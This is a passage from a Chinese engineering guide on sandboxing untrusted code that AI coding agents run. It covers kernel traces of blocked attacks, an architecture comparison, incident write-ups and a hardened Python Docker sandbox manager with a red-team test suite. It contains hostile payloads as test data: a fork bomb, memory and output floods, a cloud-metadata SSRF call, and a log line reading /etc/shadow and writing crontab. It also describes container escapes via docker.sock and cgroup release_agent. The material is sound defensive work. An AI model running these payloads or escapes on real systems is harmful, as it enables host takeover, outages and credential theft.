   - 容器内核事件 `memory.events` 中 `oom_kill` 计数 `+1`，宿主机 `dmesg` 记录 `Memory cgroup out of memory: Killed process ...`；**宿主机磁盘 Swap `si/so = 0`**，控制面与同机其他容器完全零影响！

#### 推演 3：云元数据 SSRF 窃密（`urllib.request.urlopen("http://169.254.169.254/latest/meta-data/")`）
1. **套接字创建**：Python 调用 `socket(AF_INET, SOCK_STREAM, IPPROTO_TCP)`。注意在 `--network=none` 下 `socket()` 系统调用本身会成功返回一个合法 `fd`，因为容器仍拥有独立的 Network Namespace（内含 `lo` 环回设备）。
2. **路由表硬阻断**：紧接着 Python 发起 `connect(fd, {sin_family=AF_INET, sin_addr=169.254.169.254, sin_port=80})` → 内核进入 `net/ipv4/tcp_ipv4.c :: tcp_v4_connect()` → 调用 `ip_route_connect()` 查询当前容器 `netns` 的路由表（FIB）；
3. **无路由瞬间拒绝**：当前 `netns` 中仅有 `lo`（`127.0.0.0/8`），**不存在 `eth0` 虚拟网卡、不存在 `169.254.0.0/16` 链路路由、也没有 `0.0.0.0/0` 默认网关**。内核连一个以太网帧都未构造，直接在内核态同步返回 **`-ENETUNREACH`（`errno = 101`, `Network is unreachable`）**！
4. **结果与耗时**：Python 在 **< 0.5 ms** 内抛出 `URLError: <urlopen error [Errno 101] Network is unreachable>`（退出码 `1`）；在受控 `--internal` Egress Proxy 模式下，代理层解析到 IP 落入 `169.254.0.0/16` 封禁 CIDR，同样在未建连上游前直接返回 HTTP `403 Forbidden`。

#### 推演 4：根文件系统篡改与 `/tmp` 恶意二进制落地执行（`open("/etc/passwd", "a")` & `/tmp/exploit`）
1. **尝试覆写 `/etc/passwd`**：脚本发起 `openat(AT_FDCWD, "/etc/passwd", O_WRONLY|O_APPEND)` → Linux VFS 进入 `fs/open.c :: do_filp_open()` → `may_open()` 检查目标路径所属挂载点的标志位 `mnt->mnt_flags & MNT_READONLY`（由 `--read-only` 在 OverlayFS 根挂载点设置）；
2. **VFS 挂载层先于权限层拦截**：内核无需甚至检查 DAC 权限，直接在挂载层拒绝写入并返回 **`-EROFS`（`errno = 30`, `Read-only file system`）**！
3. **尝试改道 `/tmp` 释放 ELF 二进制并运行**：攻击者发现 `/tmp` 可写，于是写入恶意二进制 `/tmp/pwn` 并 `chmod +x /tmp/pwn`，随后调用 `execve("/tmp/pwn", ...)` → 内核 `fs/exec.c :: do_open_execat()` 检查挂载标志位 `path_noexec(&file->f_path)`，命中 `--tmpfs /tmp:...,noexec` 设置的 `MNT_NOEXEC` 标志 → 直接返回 **`-EACCES`（`errno = 13`, `Permission denied`）**！

#### 推演 5：提权攻击（滥用 SUID 二进制 / 加载内核模块 `init_module` / 注入 `bpf` 或 `ptrace`）
1. **路径 A（调用容器镜像内残留的 `setuid-root` 二进制如 `/bin/su`）**：进程发起 `execve("/bin/su", ...)` → 内核 `fs/exec.c :: bprm_fill_uid()` 检查到当前任务置位了 **`PR_SET_NO_NEW_PRIVS`（`task_no_new_privs(current) == true`）** → 强制忽略文件 `S_ISUID` 位，进程有效用户 ID 仍死锁在 `euid = 65534 (nobody)`，后续越权操作返回 **`-EPERM`（`errno = 1`）** 或 **`-EACCES`（`errno = 13`）**。
2. **路径 B（直接发起高危内核调用 `bpf()` / `ptrace()` / `init_module()` / `io_uring_setup()`）**：
   - **第一道闸门（Seccomp-BPF）**：CPU 陷入内核 `do_syscall_64()` 后，在调用真正 syscall handler 之前先进入 `kernel/seccomp.c :: __seccomp_filter()`，匹配定制规则命中 `SCMP_ACT_ERRNO(1)`，瞬间短路返回 **`-EPERM`（`errno = 1`, `Operation not permitted`）**——恶意代码甚至触碰不到 `io_uring` 或 `bpf` 子系统的第一行代码！
   - **第二道闸门（Capabilities 纵深兜底）**：即便某次误配漏掉了 Seccomp 规则，进入子系统后 `capable(CAP_SYS_MODULE)` / `capable(CAP_SYS_ADMIN)` 检查进程有效权限掩码 `CapEff = 0x0000000000000000`（`--cap-drop=ALL`），照样返回 **`-EPERM`（`errno = 1`）**！

| 红队攻击载荷 | 入口 Linux Syscall | 命中内核拦截钩子 | 精确返回 `errno` / 信号 | 容器退出码 | 拦截耗时 | 宿主机影响 |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **1. Fork Bomb** `:(){ :|:& };:` | `clone()` / `clone3()` | `cgroup_can_fork()` (`pids.max=64`) | `-EAGAIN` (`errno=11`) | `2` / `137` | `< 50 ms` 撞墙 | 仅占 64 PID，CPU≤1 核，宿主机零抖动 |
| **2. Memory Bomb** `bytearray(512M)` | `mmap()` + 缺页写 | `mem_cgroup_charge()` (`memory.max=256m`, `swap.max=0`) | `SIGKILL` (信号 9) | **`137`** (`OOMKilled`) | `~40–120 ms` | 宿主机 Swap 写入 `0 KB`，邻居家零抖动 |
| **3. IMDS SSRF** `169.254.169.254` | `connect()` | `ip_route_connect()` (无 `eth0` 与默认路由) | `-ENETUNREACH` (`errno=101`) | `1` (异常) | `< 0.5 ms` | 零以太网包发出，IAM 凭据绝对不可达 |
| **4. 篡改 `/etc/passwd` & `/tmp` 执行** | `openat()` / `execve()` | VFS `MNT_READONLY` & `MNT_NOEXEC` | `-EROFS` (`30`) / `-EACCES` (`13`) | `1` / `126` | `< 0.2 ms` | 镜像层完好无损，落地二进制无法执行 |
| **5. `setuid` / `init_module` / `io_uring`** | `execve()` / `init_module()` / `io_uring_setup()` | `PR_SET_NO_NEW_PRIVS` → `__seccomp_filter()` → `capable()` | `-EPERM` (`errno=1`) | `1` / `126` | `< 0.1 ms` | 零内核代码路径暴露，提权彻底阻断 |

---

### 2.6 生产架构选型决策树与定量对比

并非所有场景都需要一上来就搭建裸金属 Firecracker 集群，也并非所有场景都能拿加固 Docker 凑合。按 **「代码信任度 → 多租户合规红线 → 硬件 `/dev/kvm` 支持 → GPU 直通需求」** 四步即可精准收敛到最优架构：

```mermaid
flowchart TD
    START["Agent 执行引擎架构选型"] --> Q1{"是否执行 LLM 生成或外部不可信代码?"}
    Q1 -- "否 (纯内部固定受审脚本)" --> T0["受限子进程 + Path Jail + 环境变量剥离 + 超时截断"]
    Q1 -- "是 (Coding / CodeAct / 外部插件)" --> Q2{"是否面向公有云多租户 / 强内核隔离合规?"}
    Q2 -- "否 (单租户内网 CI / 内部可信团队)" --> T1["Hardened Docker runc + 定制 Seccomp-BPF + Egress Proxy"]
    Q2 -- "是 (跨租户不可信代码混部)" --> Q3{"宿主机是否支持 /dev/kvm (裸金属或嵌套虚拟化)?"}
    Q3 -- "否 (普通公有云 VM / 标准 K8s 节点)" --> T2["gVisor runsc (Sentry 用户态内核 + Gofer 代理)"]
    Q3 -- "是 (支持硬件虚拟化 KVM)" --> Q4{"沙箱内是否需要 GPU 直通 (CUDA / PCIe)?"}
    Q4 -- "是 (ML 训练 / GPU Kernel 评测)" --> T3["Kata Containers (Cloud Hypervisor / QEMU) + VFIO GPU 直通"]
    Q4 -- "否 (通用 Python / Node / Shell 沙箱)" --> T4["Firecracker MicroVM + UFFD 内存快照 + Warm Pool"]
```

| 隔离层级 / 方案 | 冷启动延迟 | 暖池 / 快照拉起 | 单实例静态内存开销 | Syscall / 小文件 IO 开销 | 内核安全边界 | GPU 直通（CUDA/PCIe） | 典型生产适用场景 |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **受限 Subprocess + Policy** | `< 15 ms` | `< 5 ms` | `~15 MiB` | `1.0×`（原生） | **极弱**（共享 OS 与宿主机内核） | 原生共享 | 本地离线教学 Kata、确定性受审内部脚本（**禁用于生产不可信代码**） |
| **Hardened Docker (`runc`)** | `300–2,000 ms` | `10–30 ms`（`exec`） | `10–30 MiB` | `~1.02×`（近原生） | **中等**（Namespaces + cgroups + Seccomp，仍共享 ~300 Syscall 宿主机内核） | **极成熟**（NVIDIA Container Toolkit） | 单租户内网 SWE-bench 评测、企业私有部署内部 Coding Agent |
| **gVisor (`runsc`)** | `150–500 ms` | `15–40 ms` | `15–50 MiB` | **`2.0–5.0×`**（高频 `stat/open` 穿 Sentry+Gofer 四跳） | **强**（Go 用户态内核 Sentry，仅暴露 ~50–70 宿主机 Syscall） | 实验性受限（`nvproxy` 维护成本高） | 无 `/dev/kvm` 的公有云 K8s 集群（如标准 GKE/EKS）、轻量 Python/Web 沙箱 |
| **Kata Containers (`QEMU` / `CH`)** | `300–900 ms` | `50–150 ms` | `30–120 MiB` | `~1.08×`（VirtIO-FS / VirtIO-Blk） | **极强**（KVM 硬件虚拟化 + 独立 Guest 内核） | **支持**（VFIO PCIe 直通，成熟度高） | 需要硬件强隔离 **且** 必须支持 GPU/复杂设备的企业级 AI 容器平台 |
| **Firecracker MicroVM + Snapshot** | `~125–180 ms` | **`5–15 ms`**（UFFD） | **`~5 MiB` VMM** + 按需缺页 RAM | `~1.05×`（VirtIO MMIO 近原生） | **极强**（KVM 硬件边界 + ~50k LOC Rust VMM + Jailer） | **不支持**（主动砍掉 PCIe 总线换极简攻击面） | E2B / Modal / AWS Lambda 级公有云多租户高密度 Coding Agent 平台 |

---

### 2.7 真实生产事故现场与排障诊断手册（War Stories & Debugging Playbook）

#### 事故 1：挂载 `/var/run/docker.sock`（DooD）或漏配 `--cap-drop=ALL` 导致容器逃逸接管宿主机 Root

- **① 事故现象与日志**：
  某团队的 DevOps Coding Agent 需要帮开发者调试 Dockerfile 并跑集成测试，工程师图省事在沙箱启动参数里加了 `-v /var/run/docker.sock:/var/run/docker.sock`（或在另一个集群为了“解决权限报错”随手加了 `--privileged`）。某天 Agent 读取了一个外部恶意 PR 里的测试脚本，5 秒后安全监控平台突然拉响最高级别告警：
  ```text
  [CRITICAL][Falco] Container mounted host rootfs: container=pwn-escape image=alpine
    cmd="chroot /host sh -c 'cat /etc/shadow; echo ... >> /etc/crontab'"
    parent_uid=0 host_node=agent-worker-07.prod
  [AUDIT] type=SYSCALL arch=c000003e syscall=165(mount) success=yes comm="sh" key="cgroup_escape"
  ```
- **② 底层根因链**：
  1. **挂载宿主机 `docker.sock` 在安全权限上 100% 等价于给容器发了一张免密宿主机 `root` 门禁卡**！恶意代码只需在容器内发一条 HTTP POST 到 Unix Socket（甚至无需安装 `docker` CLI，10 行 Python `socket.AF_UNIX` 即可完成），即可指令宿主机 `dockerd` 启动一个新容器挂载宿主机根目录 `-v /:/host`，瞬间完全接管宿主机。
  2. 同样地，若误开 `--privileged` 或保留了 `CAP_SYS_ADMIN`，攻击者可在容器内挂载 cgroup v1 `rdma`/`memory` 子系统并写入 `notify_on_release=1` 与 `release_agent=/宿主机路径/payload.sh`，借宿主机内核自动以真 `root` 身份在宿主机命名空间执行恶意脚本！
- **③ 一线诊断命令**：
  ```bash
  # 1. 一键核查所有运行中沙箱是否违规挂载 docker.sock、开启特权或未清空 Capabilities
  docker ps -q --filter label=managed_by=agent_sandbox | xargs -r docker inspect \
    --format '{{.Name}} | Priv={{.HostConfig.Privileged}} | CapDrop={{.HostConfig.CapDrop}} | CapAdd={{.HostConfig.CapAdd}} | Binds={{.HostConfig.Binds}}'

  # 2. 查看目标容器进程在内核中实际持有的 Capabilities 位掩码（安全值必须全为 0000000000000000）
  PID=$(docker inspect --format '{{.State.Pid}}' <container_id>)
  grep -E '^(Uid|CapEff|CapPrm|CapBnd|NoNewPrivs)' /proc/$PID/status
  capsh --decode=$(awk '/CapEff/{print $2}' /proc/$PID/status)

  # 3. 审计宿主机近期异常特权容器创建记录
  journalctl -u docker.service --since "15 min ago" | grep -iE "Privileged|docker.sock|Binds"
  ```
- **④ 生产修复与 CI 防回归门禁**：
  - **架构根治**：绝对禁止向沙箱容器挂载宿主机 `docker.sock` 或任何宿主机敏感路径！若 Agent 确实需要构建镜像，必须改用无特权用户态构建器（**Rootless `BuildKit` / `Kaniko`**）或直接在独立 **Firecracker MicroVM** 内部运行独立嵌套 `dockerd`（爆炸半径锁死在单租户 VM 内）。
  - **CI / Admission 防回归门禁**：在 Kubernetes 集群部署 OPA Gatekeeper / Kyverno 准入策略，在单机编排层增加启动前断言：强制校验 `Privileged == false`、`CapDrop == ["ALL"]`、`CapAdd == []`、`SecurityOpt` 包含 `no-new-privileges:true`、且挂载路径列表严禁出现 `/var/run/docker.sock`、`/proc`、`/sys`、`/`。

#### 事故 2：设置了 `--memory=256m` 却漏设 `--memory-swap=256m`，单条内存炸弹拖垮整台 64 核宿主机 10 分钟

- **① 事故现象与日志**：
  某数据分析 Agent 平台为每个沙箱配置了 `--memory=256m`，以为稳如泰山。上线后某用户让 Agent 用 `pandas` 笛卡尔积拼接两张大表，瞬间申请 500MB 内存。诡异的是，**这个沙箱整整 10 分钟都没有 OOM 退出**；与此同时，同机部署的另外 42 个正常用户的沙箱 P99 延迟从 `120 ms` 暴涨至 `18,400 ms`，控制面健康检查连续超时触发大面积摘流雪崩！宿主机 `vmstat 1` 与 `dmesg` 抓到的现场触目惊心：
  ```text
  # vmstat 1 (si/so 每秒换入换出数万 KB，wa I/O 等待飙升至 74%！)
  procs -----------memory---------- ---swap-- -----io---- -system-- ------cpu-----
   r  b   swpd    free   buff  cache   si   so    bi    bo   in   cs us sy id wa st
   4 38 261888  142012   8120  94320 48200 51920 48204 52108 18420 62100 12 14  0 74  0
  ```
- **② 底层根因链**：
  在 Docker CLI 语义中，`--memory-swap` 表示的是 **`RAM + Swap` 的总和**！当运维只传了 `--memory=256m` 而省略 `--memory-swap` 时，Docker Daemon 会默认把 `MemorySwap` 设为 **`2 × Memory = 512m`**（如果宿主机开启了 Swap 分区）。于是该恶意/失控容器在吃满 256MB 物理内存后，并不会触发 cgroup OOM Killer，而是获准继续疯狂向宿主机磁盘 Swap 刷入另外 256MB 匿名页！当 Python/NumPy 随机遍历这个 480MB 数组时，每访问一页就发生一次硬缺页（Major Page Fault），内核 `kswapd0` 线程满载运转把整块 NVMe 磁盘的 IOPS 队列彻底塞爆，导致宿主机上所有其他容器的文件读取、镜像层访问与日志写入全员卡死！
- **③ 一线诊断命令**：
  ```bash
  # 1. 检查运行中容器的 Memory 与 MemorySwap 配置（健康状态必须严格相等！）
  docker inspect --format '{{.Name}} Mem={{.HostConfig.Memory}} Swap={{.HostConfig.MemorySwap}}' $(docker ps -q)

  # 2. 直接查看 cgroups v2 实时内存与 Swap 消耗（swap.max 必须为 0！）
  CGRP=$(find /sys/fs/cgroup -name "*<container_id_prefix>*" -type d | head -n 1)
  cat "$CGRP/memory.max" "$CGRP/memory.swap.max" "$CGRP/memory.current" "$CGRP/memory.swap.current"

  # 3. 实时定位消耗 IO/Swap 最严重的 cgroup 与 OOM 记录
  systemd-cgtop -m -n 1
  dmesg -T | grep -iE "oom|killed process|memory cgroup" | tail -n 20
  ```
- **④ 生产修复与 CI 防回归门禁**：
  - **双层彻底封堵**：① 容器编排代码**必须显式传入相等的 `--memory={M}m --memory-swap={M}m`**（对应 cgroups v2 `memory.swap.max = 0`）；② 生产沙箱宿主机节点在系统初始化层直接执行 `swapoff -a` 并注释 `/etc/fstab` 中的 swap 条目（符合 Kubernetes 节点最佳实践）。
  - **CI 红队防回归门禁**：自动化红队测试套件必跑 `bytearray(384 * 1024 * 1024)` 载荷，硬性断言：① 容器内进程必须在 **`< 2.0 s`** 内被干脆利落斩杀；② 返回 `exit_code == 137`；③ 宿主机 `/proc/vmstat` 中 `pswpin`/`pswpout` 增量严格为 `0`！

#### 事故 3：沙箱内失控 `print()` 吐出 500MB 标准输出，反杀宿主机 Sandbox Orchestrator 控制面进程

- **① 事故现象与日志**：
  某天下午，整个 Coding Agent 平台的 Sandbox Orchestrator 服务突然连续重启，Kubernetes 报 `CrashLoopBackOff (OOMKilled, Exit Code 137)`，在线 120 个用户的会话全部瞬间中断！排查时工程师满头雾水：“所有沙箱容器都加了 `--memory=128m --memory-swap=128m` 呀，怎么容器一个都没死，反倒是 2GB 内存的控制面进程自己 OOM 了？”
  翻看重启前的指标与堆栈日志，真相浮出水面：
  ```text
  [ERROR] asyncio task exec_cmd(session=sbx-9f21a0) waiting on proc.communicate()...
  [WARN]  orchestrator_rss_mb=1894.2 -> 2047.8 (limit=2048.0 MB)
  [FATAL] Pod sandbox-orchestrator-7c9d8 terminated: Reason=OOMKilled (ExitCode=137)
  # 事后查容器内命令审计日志：
  cmd="python3 -c 'for i in range(100000): print(\"ROW_DATA_\" * 1000)'"
  ```
- **② 底层根因链**：
  1. **经典控制面反杀漏洞**：容器内脚本循环 `print()` 时，自己进程内存永远只需要几十 KB 复用缓冲区（**完全不触发容器 128MB 内存限制**！），却能以管道极限吞吐量（**300~800 MB/s**）疯狂向 `stdout` 写入 500MB+ 垃圾文本；
  2. **致命的代码写法**：控制面代码写了 `out, err = await proc.communicate()`，**在 `communicate()` 返回之后才做 `out[:65536]` 截断**！`communicate()` 会死等子进程退出并把 500MB 原始字节全部缓存在宿主机 Python 堆内存中，加上 `bytearray` 扩容拷贝与 `.decode("utf-8")` 字符串对象膨胀（2~3× 放大），只要同时有 2~3 个用户脚本打印大表或进入打印死循环，2GB 内存的 Orchestrator 进程 3 秒内即被反杀！
  3. **次生灾害**：如果没加 `--log-driver=none`，Docker Daemon 还会把这 500MB 全量封装成 JSON 行写入宿主机 `/var/lib/docker/containers/<cid>/*-json.log`，几轮下来直接把宿主机根分区磁盘写满至 100%！
- **③ 一线诊断命令**：
  ```bash
  # 1. 检查控制面进程内存飙升与打开的 docker exec 管道连接数
  ps aux --sort=-%mem | head -n 15
  ss -xp | grep -c "docker.sock"

  # 2. 检查宿主机容器日志是否出现数百 MB 巨型 json.log 吞噬磁盘
  du -sh /var/lib/docker/containers/*/*-json.log 2>/dev/null | sort -hr | head -n 10

  # 3. 实时观察所有运行中沙箱的 IO 与内存占用，识别疯狂吐日志的异常会话
  docker stats --no-stream --format "table {{.Name}}\t{{.CPUPerc}}\t{{.MemUsage}}\t{{.PIDs}}\t{{.BlockIO}}"
  ```
- **④ 生产修复与 CI 防回归门禁**：
  - **流式增量限长读取**：彻底废除 `proc.communicate()` 承接不可信输出！改用 `_read_stream_capped(stream, max_bytes)` 分块（4 KiB）边读边计数——一旦达到 `max_output_bytes`（例如 `64 KiB`）立即停止追加缓冲区、标记 `truncated=True`，并立刻 `kill` 掉失控命令，绝不放任其继续往控制面灌水；同时沙箱启动必加 `--log-driver=none`。
  - **CI 红队防回归门禁**：红队套件新增载荷 `while True: print("X" * 4096)`（定时 3s），硬性断言：① `res.truncated is True`；② `len(res.stdout.encode()) <= max_output_bytes`；③ 控制面进程峰值 RSS 增量 `< 5 MB`！

---

## 3. 工程实战与最小可运行代码

### 3.1 生产级加固异步 `DockerSandboxManager`（含流式防 OOM 截断、孤儿清扫与 7 项红队压测）

下面的生产级实现直接吸收了上文 3 起生产事故的血泪教训：
- 全程使用 `asyncio.create_subprocess_exec` 严格参数数组调用（杜绝宿主机 Shell 注入）；
- 用**增量流式限长读取器 `_read_stream_capped()`** 替代危险的 `proc.communicate()`，彻底根除 500MB stdout 炸弹反杀控制面；
- 强制齐备 `--user 65534:65534`、`--cap-drop=ALL`、`no-new-privileges:true`、`--read-only`、`--tmpfs`（含 `noexec,nosuid,nodev,mode=1777`）、`--memory == --memory-swap`、`--pids-limit`、`--ulimit`、`--log-driver=none`、`--network=none`；
- 内置启动期孤儿容器清扫 `cleanup_orphans()`、带路径穿越校验的 `write_file()` / `read_file()`、双保险超时进程组强杀 + 超时自动标脏（`tainted`）与 **7 项红队自动验收套件**。

```python
import asyncio
import base64
import time
import uuid
from dataclasses import dataclass, field
from pathlib import PurePosixPath


@dataclass
class ExecResult:
    exit_code: int
    stdout: str
    stderr: str
    timed_out: bool = False
    truncated: bool = False
    elapsed_ms: float = 0.0


@dataclass
class SandboxSession:
    session_id: str
    container_name: str
    created_at: float = field(default_factory=time.time)
    last_active: float = field(default_factory=time.time)
    tainted: bool = False


class DockerSandboxManager:
    """生产级加固异步 Docker 代码沙箱管理器（Reasoning / Execution Plane 物理分离）。"""

    LABEL_KEY = "managed_by=agent_sandbox"

    def __init__(
        self,
        image: str = "python:3.11-slim",
        memory_mb: int = 256,
        cpus: str = "1.0",
        pids_limit: int = 64,
        idle_ttl_s: float = 300.0,
        max_lifetime_s: float = 1800.0,
        max_output_bytes: int = 64 * 1024,
        seccomp_profile: str | None = None,
    ):
        self.image = image
        self.memory_mb = memory_mb
        self.cpus = cpus
        self.pids_limit = pids_limit
        self.idle_ttl_s = idle_ttl_s
        self.max_lifetime_s = max_lifetime_s
        self.max_output_bytes = max_output_bytes
        self.seccomp_profile = seccomp_profile
        self.sessions: dict[str, SandboxSession] = {}
        self._reaper_task: asyncio.Task[None] | None = None

    @staticmethod
    async def _read_stream_capped(
        stream: asyncio.StreamReader | None,
        max_bytes: int,
        cap_hit_event: asyncio.Event,
    ) -> tuple[bytes, bool]:
        """增量流式限长读取器：绝不在内存缓冲超过 max_bytes 的不可信输出，根除 500MB stdout 炸弹。"""
        if stream is None:
            return b"", False
        buf = bytearray()
        truncated = False
        while True:
            chunk = await stream.read(4096)
            if not chunk:
                break
            remaining = max_bytes - len(buf)
            if remaining > 0:
                buf.extend(chunk[:remaining])
            if len(chunk) > remaining:
                truncated = True
                cap_hit_event.set()
                break
        return bytes(buf), truncated

    async def _run_cli_capped(
        self,
        *args: str,
        timeout: float = 30.0,
        max_output_bytes: int | None = None,
    ) -> tuple[int, bytes, bytes, bool, bool]:
        limit = self.max_output_bytes if max_output_bytes is None else max_output_bytes
        proc = await asyncio.create_subprocess_exec(
            *args,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        cap_hit = asyncio.Event()
        out_task = asyncio.create_task(self._read_stream_capped(proc.stdout, limit, cap_hit))
        err_task = asyncio.create_task(self._read_stream_capped(proc.stderr, limit, cap_hit))
        wait_task = asyncio.create_task(proc.wait())
        cap_task = asyncio.create_task(cap_hit.wait())

        timed_out = False
        try:
            done, _ = await asyncio.wait(
                {wait_task, cap_task},
                timeout=timeout,
                return_when=asyncio.FIRST_COMPLETED,
            )
            if not done:
                timed_out = True
                proc.kill()
            elif cap_task in done and not wait_task.done():
                # 一旦触发输出字节熔断，立即终止宿主机 exec 管道并尽快退出
                proc.kill()
            await proc.wait()
        finally:
            cap_task.cancel()
            out_bytes, out_trunc = await out_task
            err_bytes, err_trunc = await err_task

        rc = proc.returncode if proc.returncode is not None else -1
        return rc, out_bytes, err_bytes, timed_out, (out_trunc or err_trunc)

    @staticmethod
    def _validate_rel_posix_path(rel_path: str) -> str:
        """拒绝绝对路径、空字节与 '..' 目录穿越。"""
        if "\x00" in rel_path or rel_path.startswith("/"):
            raise ValueError(f"Absolute or null-byte path rejected: {rel_path!r}")
        norm = PurePosixPath(rel_path)
        if any(part == ".." for part in norm.parts):
            raise ValueError(f"Path traversal rejected: {rel_path!r}")
        return str(norm)

    async def cleanup_orphans(self) -> int:
        """服务启动时清理上次异常崩溃残留的 managed_by=agent_sandbox 孤儿容器。"""
        rc, out, _, _, _ = await self._run_cli_capped(
            "docker", "ps", "-aq", "--filter", f"label={self.LABEL_KEY}", timeout=10.0
        )
        if rc != 0:
            return 0
        cids = [line.strip() for line in out.decode(errors="replace").splitlines() if line.strip()]
        if cids:
            await self._run_cli_capped("docker", "rm", "-f", *cids, timeout=15.0)
        return len(cids)

    async def create_session(self) -> SandboxSession:
        sid = uuid.uuid4().hex[:12]
        cname = f"agent-sbx-{sid}"
        mem = f"{self.memory_mb}m"
        cmd = [
            "docker", "run", "-d", "--rm", "--name", cname,
            "--label", self.LABEL_KEY,
            "--user", "65534:65534",
            "--cap-drop=ALL",
            "--security-opt=no-new-privileges:true",
            "--read-only",
            "--workdir", "/workspace",
            "--network=none",
            "--log-driver=none",
            "--tmpfs", "/workspace:rw,nosuid,nodev,size=128m,mode=1777",
            "--tmpfs", "/tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777",
            f"--cpus={self.cpus}",
            f"--memory={mem}",
            f"--memory-swap={mem}",          # 关键：与 --memory 相等 => memory.swap.max=0
            f"--pids-limit={self.pids_limit}",
            "--ulimit", "nofile=256:256",
            "--ulimit", "fsize=33554432",
            "-e", "PYTHONDONTWRITEBYTECODE=1",
            "-e", "HOME=/tmp",
            "-e", "OPENBLAS_NUM_THREADS=2",
            "-e", "OMP_NUM_THREADS=2",
        ]
        if self.seccomp_profile:
            cmd.extend(["--security-opt", f"seccomp={self.seccomp_profile}"])
        cmd.extend([self.image, "sleep", "infinity"])

        rc, _, err, _, _ = await self._run_cli_capped(*cmd, timeout=20.0)
        if rc != 0:
            raise RuntimeError(f"Failed to start sandbox {cname}: {err.decode(errors='replace')}")
        sess = SandboxSession(session_id=sid, container_name=cname)
        self.sessions[sid] = sess
        return sess

    async def write_file(self, session_id: str, rel_path: str, content: bytes) -> None:
        safe_rel = self._validate_rel_posix_path(rel_path)
        b64 = base64.b64encode(content).decode("ascii")
        py = (
            "import base64, os, pathlib; "
            "root = pathlib.Path('/workspace').resolve(); "
            f"p = pathlib.Path(os.path.realpath(root / {safe_rel!r})); "
            "assert p.is_relative_to(root), 'symlink escape'; "
            "p.parent.mkdir(parents=True, exist_ok=True); "
            f"p.write_bytes(base64.b64decode({b64!r}))"
        )
        res = await self.exec_cmd(session_id, ["python3", "-I", "-c", py], timeout=10.0)
        if res.exit_code != 0:
            raise RuntimeError(f"write_file failed: {res.stderr}")

    async def read_file(self, session_id: str, rel_path: str, max_bytes: int = 64 * 1024) -> bytes:
        safe_rel = self._validate_rel_posix_path(rel_path)
        py = (
            "import base64, os, pathlib, sys; "
            "root = pathlib.Path('/workspace').resolve(); "
            f"p = pathlib.Path(os.path.realpath(root / {safe_rel!r})); "
            "assert p.is_relative_to(root), 'symlink escape'; "
            f"data = p.read_bytes()[:{max_bytes}]; "
            "sys.stdout.write(base64.b64encode(data).decode('ascii'))"
        )
        res = await self.exec_cmd(session_id, ["python3", "-I", "-c", py], timeout=10.0)
        if res.exit_code != 0:
            raise RuntimeError(f"read_file failed: {res.stderr}")
        return base64.b64decode(res.stdout.strip())

    async def exec_cmd(self, session_id: str, command: list[str], timeout: float = 10.0) -> ExecResult:
        sess = self.sessions[session_id]
        sess.last_active = time.time()
        t0 = time.perf_counter()
        inner_timeout = max(1, int(timeout))
        # 容器内用 timeout -k 1 -s KILL 包裹独立进程组，确保超时连同孙子进程一网打尽
        full_cmd = [
            "docker", "exec", sess.container_name,
            "timeout", "-k", "1", "-s", "KILL", str(inner_timeout), *command,
        ]
        rc, out, err, timed_out, truncated = await self._run_cli_capped(*full_cmd, timeout=timeout + 2.0)
        elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 1)
        if rc == 137 and not timed_out and elapsed_ms >= (inner_timeout - 0.2) * 1000.0:
            timed_out = True
        if timed_out or truncated:
            # 发生超时或输出炸弹熔断时标记容器可能残留后台进程，供上层决定重建干净实例
            sess.tainted = True
        return ExecResult(
            exit_code=rc,
            stdout=out.decode("utf-8", errors="replace"),
            stderr=err.decode("utf-8", errors="replace"),
            timed_out=timed_out,
            truncated=truncated,
            elapsed_ms=elapsed_ms,
        )

    async def destroy_session(self, session_id: str) -> None:
        sess = self.sessions.pop(session_id, None)
        if sess:
            await self._run_cli_capped("docker", "rm", "-f", sess.container_name, timeout=10.0)

    def start_reaper(self, interval_s: float = 30.0) -> None:
        async def _loop() -> None:
            while True:
                await asyncio.sleep(interval_s)
                now = time.time()
                expired = [
                    sid for sid, s in list(self.sessions.items())
                    if (now - s.last_active > self.idle_ttl_s)
                    or (now - s.created_at > self.max_lifetime_s)
                ]
                for sid in expired:
                    await self.destroy_session(sid)

        self._reaper_task = asyncio.create_task(_loop())


async def run_redteam_suite() -> None:
    mgr = DockerSandboxManager(memory_mb=128, pids_limit=32, max_output_bytes=16 * 1024)
    cleaned = await mgr.cleanup_orphans()
    print(f"[INIT] cleaned_orphans={cleaned}")
    sess = await mgr.create_session()
    try:
        tests = [
            ("1_normal_py", ["python3", "-I", "-c", "print(sum(range(100)))"], 5.0),
            ("2_readonly_etc", ["sh", "-c", "touch /etc/pwned"], 5.0),
            ("3_fork_bomb", ["sh", "-c", "f(){ f|f& }; f"], 3.0),
            ("4_oom_bomb", ["python3", "-I", "-c", "x = bytearray(256 * 1024 * 1024)"], 5.0),
            ("5_cpu_loop", ["python3", "-I", "-c", "while True: pass"], 2.0),
            ("6_stdout_flood", ["python3", "-I", "-c", "while True: print('X' * 4096)"], 3.0),
            ("7_imds_escape", ["python3", "-I", "-c", "import urllib.request; urllib.request.urlopen('http://169.254.169.254', timeout=2)"], 4.0),
        ]
        for name, cmd, ttl in tests:
            res = await mgr.exec_cmd(sess.session_id, cmd, timeout=ttl)
            preview = (res.stderr or res.stdout).strip().replace("\n", " ")[:64]
            print(
                f"[{name:<15}] exit={res.exit_code:<4} timeout={str(res.timed_out):<5} "
                f"trunc={str(res.truncated):<5} ms={res.elapsed_ms:<7} preview={preview}"
            )
    finally:
        await mgr.destroy_session(sess.session_id)


if __name__ == "__main__":
    asyncio.run(run_redteam_suite())
```

### 3.2 预期定量观测输出表（Red-Team 7 项载荷基线）

在 Linux Docker Engine（cgroups v2，4 vCPU / 8GB RAM）运行上述 `run_redteam_suite()` 时的典型实测基准：

| 载荷名称 | `exit_code` | `timed_out` | `truncated` | `elapsed_ms` | 控制面峰值 RSS 增量 | 安全判定与内核行为 |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| `1_normal_py` | `0` | `False` | `False` | `35 ~ 85 ms` | `< 0.1 MB` | **PASS**：正常输出 `4950`，无任何宿主密钥环境变量 |
| `2_readonly_etc` | `1` | `False` | `False` | `20 ~ 45 ms` | `< 0.1 MB` | **BLOCKED**：VFS 返回 `EROFS` (`Read-only file system`) |
